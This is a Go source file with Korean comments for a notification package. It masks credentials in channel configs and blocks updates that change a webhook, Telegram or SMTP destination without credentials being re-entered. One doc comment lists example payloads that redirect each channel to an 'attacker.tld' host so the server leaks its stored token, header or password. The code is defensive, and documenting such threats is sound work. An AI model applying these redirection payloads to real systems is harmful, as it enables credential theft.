package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix 마스킹 값의 마커 접두사. API가 자격 증명을 에코할 때 이 접두사가 붙은 값으로 실제 내용을 대체,
// 업데이트 인터페이스가 이 접두사가 붙은 값을 받으면 「DB의 원래 값을 그대로 유지」로 이해」.
//
// 빈 문자열이나 특정 고정 상수 대신 접두사를 쓰는 이유는 약간의 식별 정보를 함께 담기 위함
// (MaskedValue 참조), 사용자가 「어느 봇인지」 구분할 수 있게 하되 키를 다시 붙여넣을 필요 없게 함.
const MaskedPrefix = "__masked__"

// MaskedValue 마스킹 값 하나 생성:
//
//	"__masked__"              원래 값이 너무 짧아 아무 안내도 주지 않음
//	"__masked__:…ab12cd"      원본 값의 마지막 6자리를 식별 힌트로 포함
//
// 끝 6자리만 노출하는 것은 의도적 선택임: Webhook 주소의 식별 정보가 끝부분에 있음(예 WeCom의 key,
// Feishu 봇 id), 접두사 부분은 봇마다 동일하여 식별 가치가 없음. 마지막 6자리로는 부족
// 자격 증명을 복원하지는 못하지만, 설정자가 「내 그 그룹이구나」라고 알아보기에는 충분함」.
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked 어떤 값이 마스킹 값인지(즉 인터페이스 에코 후 수정되지 않았는지) 보고).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig 설정의 복사본을 반환, 해당 채널의 자격 증명 필드를 마스킹 값으로 교체.
//
// 알 수 없는 채널 유형은 원본 설정 대신 빈 map 반환——차라리 UI 가 「구성 사용 불가」를 표시하게 함」,
// 채널 타입을 식별할 수 없을 때 자격 증명이 포함될 수 있는 원본 내용을 통째로 반환하지 말 것.
// 자격 증명이 아닌 필드는 그대로 유지해야 UI가 정상 표시됨.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers 이러한 중첩 구조는 전체를 하나의 자격 증명으로 처리: 하위 키별 판정에는 각 채널이 필요
		// 「어떤 하위 키가 자격 증명인지」에 대한 규칙 세트를 추가로 선언하는 것은 복잡도가 이득을 훨씬 초과함.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials '대상 주소가 바뀌었으나 호출 측이 ...에 대해'를 의미
// 자격 증명 필드 표명」. 조용히 통과시키거나 조용히 폐기하지 않고 이를 반환하는 이유는 참조 PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // 변경된 대상 키
	Missing []string // 명시적으로 지정되지 않은 자격 증명 키
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "대상 주소(" + strings.Join(e.Changed, ", ") + ")가 변경되었습니다. 자격 증명 필드(" +
		strings.Join(e.Missing, ", ") + ")를 함께 다시 입력하세요: 새 값을 넣거나, 비워 두어 더는 자격 증명이 필요 없음을 표시하세요. " +
		"기존 자격 증명은 이전 주소에만 유효하므로, 그대로 사용하면 새 주소에 넘겨주는 셈입니다."
}

// PrepareConfigUpdate 채널 설정을 병합하고 '대상 주소 변경'이라는 보안 민감 상황을 처리.
//
// 채널 업데이트 경로에서 순수 MergeConfig를 대체하며, 실측으로 가능한 다음 경로를 해결함:
// 대상 주소(메시지를 어디로 보낼지)와 자격 증명(어떤 신원으로 보낼지)은 서로 독립된 두 세트의 필드, 그런데 MergeConfig
// 「언급되지 않은 키」는 모두 DB의 원래 값을 유지. 따라서 채널을 PATCH 할 수 있는 사람은 누구든**주소만 변경,
// 자격 증명에 대해 언급을 회피**, 서버가 DB 의 실제 자격증명을 공격자가 제어하는 엔드포인트로 보내게 할 수 있음:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → 원본 Authorization 헤더가 요청과 함께 외부 전송됨
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<참Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → STARTTLS 그 후 사용자명과 비밀번호 제공
//
// 이 경로는 완전히 조용하며 리다이렉트에 의존하지 않음(그래서 크로스 호스트 이동 거부로 막을 수 없음),
// 게다가 본 패키지 마스킹 메커니즘의 목적을 직접 무력화함——「자격 증명을 브라우저로 되돌려 표시하지 않음」.
//
// 규칙: 어떤 목적지 키가 새 값으로 바뀌면 호출 측은 반드시 ...에 대해**각각**자격증명 키를 명시적으로 표명:
//   - 새 값 제공 → 새 값 사용
//   - 빈 문자열을 명시적으로 전달 → 해당 필드는 더 이상 자격 증명이 필요 없음(비우기 의미 유지))
//   - 마스킹 값을 그대로 전달 / 아예 이 키를 언급하지 않음 → 거부
//
// 세 번째도 거부하는 이유는 '마스킹 값'의 의미가 바로 '기존 자격증명 유지'이고, 기존 자격증명은
// 구 주소에만 유효함. 여기서는 의도적으로 「자격 증명 자동 폐기」를 하지 않음」——그 선택적 자격증명 필드 쌍
// (webhook 의 headers, email 의 password)가 조용히 「인증은 사라졌으나 인터페이스가 반환」으로 바뀜 200」,
// 에러보다 디버깅이 어려움. 차라리 운영자가 한 번 더 입력하게 함.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("등록되지 않은 채널 유형입니다: %q", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// 문자열이 아닌 자격 증명 값(예 webhook의 headers는 객체) 안에 마스킹 리터럴이 박혀 있으면,
	// 호출자가 '원값 유지' 센티넬을 구조체 내부에 넣었다는 의미. MergeConfig는 '문자열'만 인식
	// 그리고 접두사를 포함」을 마스크로, 이런 형태는 일반 객체로 간주되어 그대로 저장됨——DB에 실제로 리터럴이 남음
	// "__masked__", 이후 인증이 조용히 실효되며 어떤 에러도 없음. 차라리 거부.
	//
	// 이 검사는 반드시 위치해야 함**맨 앞**: 주소가 변하지 않았을 때 조기 반환함, 뒤에 두면 다음과 같음
	// '주소 변경' 경로 하나만 커버함(첫 버전이 이렇게 잘못 두었고 테스트가 바로 잡아냄).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// 실제로 변경된 목적지 키를 찾아냄. 마스킹 값은 '변경 안 됨'과 동일」.
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// 주소가 변경되지 않으면 일반 병합 수행(마스킹 값은 원래 값 유지, 빈 문자열은 비우기, 그 외는 덮어쓰기).
		return MergeConfig(stored, incoming), nil
	}

	// 주소가 바뀜: 각 자격증명 키에 대해 명시적 표명을 요구.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers 마스킹 센티넬을 비문자열 구조에 내장하여 제출하는 것을 거부.
//
// 마스킹 메커니즘의 전제는 「값 전체가 문자열」임. webhook 의 headers 같은 객체 필드,
// 전체 마스킹만 가능(문자열로 작성 "__masked__")또는 전체 제출; 센티넬을 객체 내부에 삽입
// '변경 없음'을 표현하지도 못하고, 실제 값으로 간주되어 DB에 저장됨.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("%s 필드의 내용에 마스킹 표시(%q)가 들어 있습니다. 이 필드는 전체를 비워 두어 기존 값을 유지하거나 전체를 새 값으로 제출해야 하며, 구조체 내부에 마스킹 표시를 끼워 넣을 수 없습니다",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue 두 설정 값의 동등성 비교. JSON 직렬화 비교를 쓰는 것은 다음도 함께 처리하기 위함
// 타입 차이——프런트가 제출한 포트는 number인데 DB에서 읽어온 것은 float64라 바로 == 오판함.
//
// 「빈 값」은 비교 전에 정규화 필요: 빈 문자열과 「키 없음」은 이 설정 모델에서 동일한 상태,
// MergeConfig 가 빈 문자열을 명시적 비우기로 간주해 해당 키를 바로 delete 하기 때문. 정규화하지 않으면, 하나의
// 항상 비워두는 선택적 대상 필드(Telegram의 base_url이 유일하게 이런 필드: 비우면 다음 사용
// 공식 주소)는 이 경로로 진행됨——
//
//	신규 생성 시 저장 base_url:""  →  첫 저장 시 MergeConfig가 키를 삭제
//	→ 두 번째 저장 시 incoming은 "", stored 키 누락, 「주소 변경됨」으로 판정됨」
//	→ 자격증명이 마스킹 값 → 400「대상 주소가 변경됨, 자격 증명 필드도 함께 다시 입력하시오」
//
// 이후 매 저장이 실패함, 사용자가 Bot Token을 다시 붙여넣지 않는 한, 그는 아무것도 바꾸지 않았는데도.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue 설정 값이 '빈 값'인지 판정」.
// 기준은 MergeConfig의 비우기 판정과 일치해야 함(strings.TrimSpace(s) == ""),
// 그렇지 않으면 「MergeConfig는 삭제해야 한다고 보고, sameConfigValue는 값이 있다고 보는」 틈이 생김.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig incoming을 stored 위에 병합, 채널 설정 업데이트에 사용.
//
// 규칙:
//   - incoming 값이 마스킹인 키 → stored 의 원래 값 유지(사용자가 이 필드를 변경하지 않음)
//   - incoming 값이 빈 문자열인 키 → 명시적 비우기로 간주하여 해당 키 삭제
//   - 나머지 키 → incoming의 값으로 덮어쓰기
//   - stored 에는 있지만 incoming에는 없는 키 → 유지(부분 업데이트 의미)
//
// 빈 문자열이 「비우기」로 간주되는지 명확히 해야 함: 프론트엔드 폼은 미입력 필드를 빈 문자열로 제출,
// 이를 유효 값으로 기록하면 「비워두어 원래 값 유지」 필드를 실제로 비워버림.
// 여기서는 명시적 비우기를 선택, 잘못 설정된 필드를 지우려 할 때 사용자에게 다른 표현 방법이 없기 때문
// (필드를 빼면 '미제공'과 '빈 값 제공'을 구분할 수 있으나 UI에는 이 구분이 필요 없음).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // 마스킹 값 = 미수정, 유지 stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
